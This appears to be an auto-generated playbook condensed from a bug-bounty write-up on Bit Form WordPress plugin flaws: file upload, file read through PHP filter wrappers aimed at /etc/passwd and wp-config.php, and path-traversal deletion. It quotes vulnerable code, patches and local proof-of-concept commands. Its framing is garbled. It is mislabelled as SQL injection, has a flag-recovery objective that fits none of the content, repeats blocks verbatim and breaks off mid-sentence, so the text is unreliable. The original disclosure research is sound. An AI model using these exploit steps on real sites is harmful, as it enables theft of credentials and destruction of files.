# How I Found My First Vulnerabilities In 6 Different WordPress Plugins (Part 1)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-802B18C16301335C`
> Repository: siunam321/CTF-Writeups
> Original path: Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

This writeup is about how I found my first real world vulnerabilities across 6 different WordPress plugins. In the first part, I'll mainly talk about 7 vulnerabilities that I've found in WordPress plugin "Bit Form", 1 of which was duplicated. In the second part, I'll share some common pitfalls in using a PHP library, which eventually led me to find exactly the same vulnerabilities in 5 different WordPress plugins that use the same PHP library. In this first part, I'll talk about how I found the following vulnerabilities in details: 1. \*Authenticated (Administrator+) Arbitrary File Upload (CVE-2024-6123) 2. Authenticated (Administrator+) Improper Input Validation via iconUpload Function to Arbitrary File Read (CVE-2024-9507) 3. Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782) 4. Authenticated (Administrator+) Arbitrary File Read And Deletion (CVE-2024-7777) 5. Authe

## Concept

This writeup is about how I found my first real world vulnerabilities across 6 different WordPress plugins. In the first part, I'll mainly talk about 7 vulnerabilities that I've found in WordPress plugin "Bit Form", 1 of which was duplicated. In the second part, I'll share some common pitfalls in using a PHP library, which eventually led me to find exactly the same vulnerabilities in 5 different WordPress plugins that use the same PHP library. In this first part, I'll talk about how I found the following vulnerabilities in details: 1. \*Authenticated (Administrator+) Arbitrary File Upload (CVE-2024-6123) 2. Authenticated (Administrator+) Improper Input Validation via iconUpload Function to Arbitrary File Read (CVE-2024-9507) 3. Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782) 4. Authenticated (Administrator+) Arbitrary File Read And Deletion (CVE-2024-7777) 5. Authe

## Objective

Reproduce the documented solution for How I Found My First Vulnerabilities In 6 Different WordPress Plugins (Part 1) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Authenticated (Administrator+) Arbitrary File Upload (CVE-2024-6123)
- The Patch
- Authenticated (Administrator+) Improper Input Validation via iconUpload Function to Arbitrary File Read (CVE-2024-9507)
- Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782)

## Tools

burpsuite, curl, python, file, git, docker

## Phases

### exploitation: Authenticated (Administrator+) Arbitrary File Upload (CVE-2024-6123)

After poking around with this plugin, building forms, I slowly understood some features in the plugin. I then started one of my code review techniques: "Sources and sinks model", where sources are user inputs, and sinks are dangerous functions. Now you may ask: What are the dangerous functions in PHP and WordPress plugin? Fortunately, researcher István Márton posted a Discord message that contains some common sinks: Nice! We can now search for common sinks! Note: I might post a version of mine f

**Expected:** class AdminAjax
{
  [...]
  public function iconUpload()
  {
    if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) {
      $inputJSON = file_get_contents('php://input');
      $input = json_decode($inputJSON);
      $uploadDirInfo = wp_upload_dir();
      $wpUploadbaseDir = $uploadDirInfo['basedir'];
      $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons';
      [...]
      $imageUrlData = file_get_contents($input->src);

      $filename = sanitize_file_name($input->id . '-' . basename($input->src));
      $uploaded = file_put_contents($icnDir . '/' . $filename, $imageUrlData);

      if ($uploaded) {
        $uploadedFile = BITFORMS_UPLOAD_BASE_URL . '/' . 'icons' . '/' . $filename;
        wp_send_json_success($uploadedFile, 200);
      }
    } else {
      [...]
    }
  }
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_icn_save_setting', [$this, 'iconUpload']);
...
class Admin_Bar
{
  [...]
  public function AdminAssets($current_screen)
  {
    [...]
    if (!defined('BITAPPS_DEV') || (defined('BITAPPS_DEV') && !BITAPPS_DEV)) {
      $build_hash = file

### analysis: The Patch

To fix this vulnerability is very straight forward. Just validate the remote fetched resource's extension is an image and MIME type is image/.*. Based on the version 2.13.4 revision log, we can see now the method is validating the extension and MIME type of the remote resource via WordPress function wp_check_filetype: Note: WordPress function wp_check_filetype also check whether the file extension matches the MIME type. If it's not match, both array type and ext will return false. You can check

**Expected:** class AdminAjax
{
  [...]
  public function iconUpload()
  {
    [...]
    $validation = wp_check_filetype($filename);
    $type = $validation['type'];

    if ($type && 0 === strpos($type, 'image/')) {
      $uploaded = file_put_contents($icnDir . '/' . $filename, $imageUrlData);
      [...]
    } else {
      [...]
    }

### exploitation: Authenticated (Administrator+) Improper Input Validation via iconUpload Function to Arbitrary File Read (CVE-2024-9507)

During writing this writeup, I realized that method iconUpload is actually vulnerable to arbitrary file read. More specifically, it's the following line: Did you spot the vulnerability in here? :D If you played CTF long enough and solved tons of web challenges, you should know that PHP has something called "wrapper". If there's a PHP built-in function that reads a file, such as file_get_contents, and has no validation in the filename, we can use PHP wrapper to read arbitrary files or even RCE (R

```php
echo file_get_contents("php://filter/convert.base64-encode/resource=file:///etc/passwd");
```

**Expected:** class AdminAjax
{
  [...]
  public function iconUpload()
  {
    [...]
    $imageUrlData = file_get_contents($input->src);
...
┌[siunam♥Mercury]-(~/bug-bounty/Wordfence/PoC/bit-form/file-read)-[2024.08.21|23:04:25(HKT)]
└> php -a                       
[...]
php > echo file_get_contents("php://filter/convert.base64-encode/resource=file:///etc/passwd");
cm9vdDp4OjA6MDpyb290Oi9yb290[...]
...
┌[siunam♥Mercury]-(/opt)-[2024.08.21|23:33:39(HKT)]
└> git clone https://github.com/synacktiv/php_filter_chains_oracle_exploit.git
[...]
┌[siunam♥Mercury]-(/opt)-[2024.08.21|23:33:42(HKT)]
└> cd php_filter_chains_oracle_exploit
...
┌[siunam♥Mercury]-(/opt/php_filter_chains_oracle_exploit)-[2024.08.21|23:34:01(HKT)]-[git://main ✔]
└> python3 filters_chain_oracle_exploit.py --target 'http://localhost/wp-admin/admin-ajax.php?action=bitforms_icn_save_setting&_ajax_nonce=7c14a2c9d5' --file '/var/www/html/wp-config.php' --parameter 'src' --headers '{"Cookie":"wordpress_86a9106ae65537651a8e456835b316ab=wordpress%7C1724424200%7C8f5DffgMa2AgY0yHu5EHCtd85HC9isw6wSaUek2PNYQ%7C92130fb11ce849391025a7643e2dbadf0cbe5db86d2a6f0f6d777f32ef48979a; wordpress_test_cookie=WP%20Cookie%20check; wordpress_logged_in_86a9

### analysis: Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782)

After finding an arbitrary file upload vulnerability, I decided to look for arbitrary file deletion. As usual, I searched for common sinks for file deletion, such as unlink(), wp_delete_file(). Well surprise, there's an unlink() sink literally 2 methods below iconUpload. That method is called iconRemove! In here, the sink is unlink(), which allows this method to delete a file. Then, the source is our JSON attribute value file. Since there's no sanitization over the file value, we can perform pat

```bash
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 08:31 test.txt
```

**Expected:** class AdminAjax
{
  [...]
  public function iconRemove()
  {
    if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) {
      $inputJSON = file_get_contents('php://input');
      $input = json_decode($inputJSON);

      $uploadDirInfo = wp_upload_dir();

      $wpUploadbaseDir = $uploadDirInfo['basedir'];
      $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR;
      if (file_exists($icnDir . $input->file)) {
        unlink($icnDir . $input->file);
        wp_send_json_success($this->getFiles(), 200);
      }
    } else {
      [...]
    }
  }
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_icon_remove', [$this, 'iconRemove']);
...
┌[siunam♥Mercury]-(~/bug-bounty/Wordfence/PoC/bit-form/file-delete)-[2024.08.22|16:30:16(HKT)]
└> docker container list                                            
CONTAINER ID   IMAGE                               COMMAND                  CREATED          STATUS          PORTS                                                                                  NAMES
9e2f4f189063   wordpress-local-testing-wordpre

### analysis: Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782) (command 2)

After finding an arbitrary file upload vulnerability, I decided to look for arbitrary file deletion. As usual, I searched for common sinks for file deletion, such as unlink(), wp_delete_file(). Well surprise, there's an unlink() sink literally 2 methods below iconUpload. That method is called iconRemove! In here, the sink is unlink(), which allows this method to delete a file. Then, the source is our JSON attribute value file. Since there's no sanitization over the file value, we can perform pat

```php
$uploadDirInfo = wp_upload_dir();

$wpUploadbaseDir = $uploadDirInfo['basedir'];
$icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR;
```

**Expected:** class AdminAjax
{
  [...]
  public function iconRemove()
  {
    if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) {
      $inputJSON = file_get_contents('php://input');
      $input = json_decode($inputJSON);

      $uploadDirInfo = wp_upload_dir();

      $wpUploadbaseDir = $uploadDirInfo['basedir'];
      $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR;
      if (file_exists($icnDir . $input->file)) {
        unlink($icnDir . $input->file);
        wp_send_json_success($this->getFiles(), 200);
      }
    } else {
      [...]
    }
  }
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_icon_remove', [$this, 'iconRemove']);
...
┌[siunam♥Mercury]-(~/bug-bounty/Wordfence/PoC/bit-form/file-delete)-[2024.08.22|16:30:16(HKT)]
└> docker container list                                            
CONTAINER ID   IMAGE                               COMMAND                  CREATED          STATUS          PORTS                                                                                  NAMES
9e2f4f189063   wordpress-local-testing-wordpre

### analysis: Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782) (command 3)

After finding an arbitrary file upload vulnerability, I decided to look for arbitrary file deletion. As usual, I searched for common sinks for file deletion, such as unlink(), wp_delete_file(). Well surprise, there's an unlink() sink literally 2 methods below iconUpload. That method is called iconRemove! In here, the sink is unlink(), which allows this method to delete a file. Then, the source is our JSON attribute value file. Since there's no sanitization over the file value, we can perform pat

```bash
root@9e2f4f189063:/var/www/html# rm /var/www/html/doesnt_exist/../test.txt
rm: cannot remove '/var/www/html/doesnt_exist/../test.txt': No such file or directory
```

**Expected:** class AdminAjax
{
  [...]
  public function iconRemove()
  {
    if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) {
      $inputJSON = file_get_contents('php://input');
      $input = json_decode($inputJSON);

      $uploadDirInfo = wp_upload_dir();

      $wpUploadbaseDir = $uploadDirInfo['basedir'];
      $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR;
      if (file_exists($icnDir . $input->file)) {
        unlink($icnDir . $input->file);
        wp_send_json_success($this->getFiles(), 200);
      }
    } else {
      [...]
    }
  }
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_icon_remove', [$this, 'iconRemove']);
...
┌[siunam♥Mercury]-(~/bug-bounty/Wordfence/PoC/bit-form/file-delete)-[2024.08.22|16:30:16(HKT)]
└> docker container list                                            
CONTAINER ID   IMAGE                               COMMAND                  CREATED          STATUS          PORTS                                                                                  NAMES
9e2f4f189063   wordpress-local-testing-wordpre

### analysis: Arbitrary File Deletion

Let's talk about arbitrary file deletion first. If we search for arbitrary file deletion sinks, such as unlink, we'll find class FileHandler method rmrf: As the method name suggested, it's similar to the Linux's rm -rf command, which recursively deletes files. With that being said, let's search where does this method is being used. If we search for method rmrf, we'll find that it has been used in 3 different methods in class AdminFormHandler, which were: deleteBlukFormEntries, deleteBlukForm, an

```php
final class FileHandler
{
  public function rmrf($dir)
  {
    if (is_dir($dir)) {
      $objects = scandir($dir);
      foreach ($objects as $object) {
        if ('.' !== $object && '..' !== $object) {
          if (is_dir($dir . DIRECTORY_SEPARATOR . $object) && !is_link($dir . DIRECTORY_SEPARATOR . $object)) {
            $this->rmrf($dir . DIRECTORY_SEPARATOR . $object);
          } else {
            unlink($dir . DIRECTORY_SEPARATOR . $object);
          }
        }
      }
      rmdir($dir);
    } else {
      unlink($dir);
    }
  }
```

### analysis: Arbitrary File Deletion via Method `deleteBlukFormEntries`

As you can see, if the source formID form exist, it'll call method rmrf to delete everything inside the formID directory. Hmm... If we can control formID and entryID, we could try to do a path traversal to delete any files in the file system! By tracing back how this method deleteBlukFormEntries is being called, we'll find that it's from class AdminAjax method deleteBlukFormEntries. (Yes, they have the same method name): Which again, it's used by AJAX action bitforms_bulk_delete_form_entries: Ju

```bash
root@9e2f4f189063:/var/www/html# echo -n 'test' > test.txt
root@9e2f4f189063:/var/www/html# chown www-data:www-data test.txt
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 11:09 test.txt
```

**Expected:** class AdminFormHandler
{
  [...]
  public function deleteBlukFormEntries($Request, $post)
  {
    if (isset($Request['formID'])) {
      $formID = wp_unslash($Request['formID']);
      $entries = wp_unslash($Request['entries']);
    } else {
      $formID = wp_unslash($post->formID);
      $entries = wp_unslash($post->entries);
    }
    if (is_null($formID) || !is_array($entries) || 0 === count($entries)) {
      return new WP_Error('empty_form', __('Invalid Form ID or Entries ID.', 'bit-form'));
    }
    $formManager = new AdminFormManager($formID);
    if (!$formManager->isExist()) {
      return new WP_Error('empty_form', __('Form does not exist.', 'bit-form'));
    }
    [...]
    if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID)) {
      $fileHandler = new FileHandler();
      foreach ($entries as $enrtyKey => $entryID) {
        $fileEntries = BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID . DIRECTORY_SEPARATOR . $entryID;
        if (file_exists($fileEn
...
class AdminAjax
{
  [...]
  public function deleteBlukFormEntries()
  {
    if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) {
      $inputJSON = file_get_cont

### analysis: Arbitrary File Deletion via Method `deleteBlukFormEntries` (command 2)

As you can see, if the source formID form exist, it'll call method rmrf to delete everything inside the formID directory. Hmm... If we can control formID and entryID, we could try to do a path traversal to delete any files in the file system! By tracing back how this method deleteBlukFormEntries is being called, we'll find that it's from class AdminAjax method deleteBlukFormEntries. (Yes, they have the same method name): Which again, it's used by AJAX action bitforms_bulk_delete_form_entries: Ju

```bash
root@9e2f4f189063:/var/www/html# ls -lah test.txt
ls: cannot access 'test.txt': No such file or directory
```

**Expected:** class AdminFormHandler
{
  [...]
  public function deleteBlukFormEntries($Request, $post)
  {
    if (isset($Request['formID'])) {
      $formID = wp_unslash($Request['formID']);
      $entries = wp_unslash($Request['entries']);
    } else {
      $formID = wp_unslash($post->formID);
      $entries = wp_unslash($post->entries);
    }
    if (is_null($formID) || !is_array($entries) || 0 === count($entries)) {
      return new WP_Error('empty_form', __('Invalid Form ID or Entries ID.', 'bit-form'));
    }
    $formManager = new AdminFormManager($formID);
    if (!$formManager->isExist()) {
      return new WP_Error('empty_form', __('Form does not exist.', 'bit-form'));
    }
    [...]
    if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID)) {
      $fileHandler = new FileHandler();
      foreach ($entries as $enrtyKey => $entryID) {
        $fileEntries = BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID . DIRECTORY_SEPARATOR . $entryID;
        if (file_exists($fileEn
...
class AdminAjax
{
  [...]
  public function deleteBlukFormEntries()
  {
    if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) {
      $inputJSON = file_get_cont

### analysis: Arbitrary File Deletion via Method `deleteBlukForm`

In here, we have the source formID. After checking the formID must be an array, it'll delete CSS files using PHP built-in function unlink and everything inside the formID directory. Just like the previous one, this method is used by class AdminAjax method deleteBlukForm, which is also used by AJAX action bitforms_bulk_delete_form: However, this time, unlike the previous one, we don't need a valid formID, as it doesn't check the formID is belonged to a legit form. Now, let's test it! First, creat

```bash
root@9e2f4f189063:/var/www/html# echo -n 'test' > test.txt
root@9e2f4f189063:/var/www/html# chown www-data:www-data test.txt
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 11:35 test.txt
```

**Expected:** public function deleteBlukForm($Request, $post)
  {
    if (isset($Request['formID'])) {
      $formID = wp_unslash($Request['formID']);
    } else {
      $formID = wp_unslash($post->formID);
    }
    if (is_null($formID) || !is_array($formID)) {
      return new WP_Error('empty_form', __('Form id is empty.', 'bit-form'));
    }
    $cssPath = BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR;
    foreach ($formID as $id) {
      unlink($cssPath . 'bitform-' . $id . '.css');
      if (file_exists($cssPath . 'bitform-layout-' . $id . '.css')) {
        unlink($cssPath . 'bitform-layout-' . $id . '.css');
      }
      if (file_exists($cssPath . 'bitform-' . $id . '-formid' . '.css')) {
        unlink($cssPath . 'bitform-' . $id . '-formid' . '.css');
      }
    }
    [...]
    $fileHandler = new FileHandler();
    foreach ($formID as $fId) {
      if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $fId)) {
        $fileHandler->rmrf(BITFORMS_UP
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_bulk_delete_form', [$this, 'deleteBlukForm']);
    [...]
  }
  [...]
  public function deleteBlukForm

### analysis: Arbitrary File Deletion via Method `deleteBlukForm` (command 2)

In here, we have the source formID. After checking the formID must be an array, it'll delete CSS files using PHP built-in function unlink and everything inside the formID directory. Just like the previous one, this method is used by class AdminAjax method deleteBlukForm, which is also used by AJAX action bitforms_bulk_delete_form: However, this time, unlike the previous one, we don't need a valid formID, as it doesn't check the formID is belonged to a legit form. Now, let's test it! First, creat

```bash
root@9e2f4f189063:/var/www/html# ls -lah test.txt
ls: cannot access 'test.txt': No such file or directory
```

**Expected:** public function deleteBlukForm($Request, $post)
  {
    if (isset($Request['formID'])) {
      $formID = wp_unslash($Request['formID']);
    } else {
      $formID = wp_unslash($post->formID);
    }
    if (is_null($formID) || !is_array($formID)) {
      return new WP_Error('empty_form', __('Form id is empty.', 'bit-form'));
    }
    $cssPath = BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR;
    foreach ($formID as $id) {
      unlink($cssPath . 'bitform-' . $id . '.css');
      if (file_exists($cssPath . 'bitform-layout-' . $id . '.css')) {
        unlink($cssPath . 'bitform-layout-' . $id . '.css');
      }
      if (file_exists($cssPath . 'bitform-' . $id . '-formid' . '.css')) {
        unlink($cssPath . 'bitform-' . $id . '-formid' . '.css');
      }
    }
    [...]
    $fileHandler = new FileHandler();
    foreach ($formID as $fId) {
      if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $fId)) {
        $fileHandler->rmrf(BITFORMS_UP
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_bulk_delete_form', [$this, 'deleteBlukForm']);
    [...]
  }
  [...]
  public function deleteBlukForm

### analysis: Arbitrary File Deletion via Method `deleteAForm`

Next up, the final method of this arbitrary file deletion, deleteAForm: Which is used by class AdminAjax method deleteAForm and AJAX action bitforms_delete_aform: Again, we can delete any files in the file system using the source formID, as there's no sanitization in the formID whatsoever. Let's test this file deletion vulnerability one last time! Create a test file: Send the following POST request: Note: This time the parameter is id instead of formID. Let's go!

```bash
root@9e2f4f189063:/var/www/html# echo -n 'test' > test.txt
root@9e2f4f189063:/var/www/html# chown www-data:www-data test.txt
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 11:43 test.txt
```

**Expected:** public function deleteAForm($Request, $post)
  {
    if (isset($Request['id'])) {
      $formID = wp_unslash($Request['id']);
    } else {
      $formID = wp_unslash($post->id);
    }
    [...]
    $fileHandler = new FileHandler();
    if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID)) {
      $fileHandler->rmrf(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID);
    }
    if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID)) {
      $fileHandler->rmrf(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID);
    }
    if (file_exists(BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR . 'bitform-' . $formID . '.css')) {
      unlink(BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR . 'bitform-' . $formID . '.css');
    }
    if (file_exists(BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR . 'bitform-layout-' . $formID . '.css')) {
      unlink(BITFORMS_CONTENT_D
...
class AdminAjax
{
  public function register()
  {
    [...]
    add_action('wp_ajax_bitforms_delete_aform', [$this, 'deleteAForm']);
    [...]
  }
  [...]
  public function deleteAForm()
  {

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
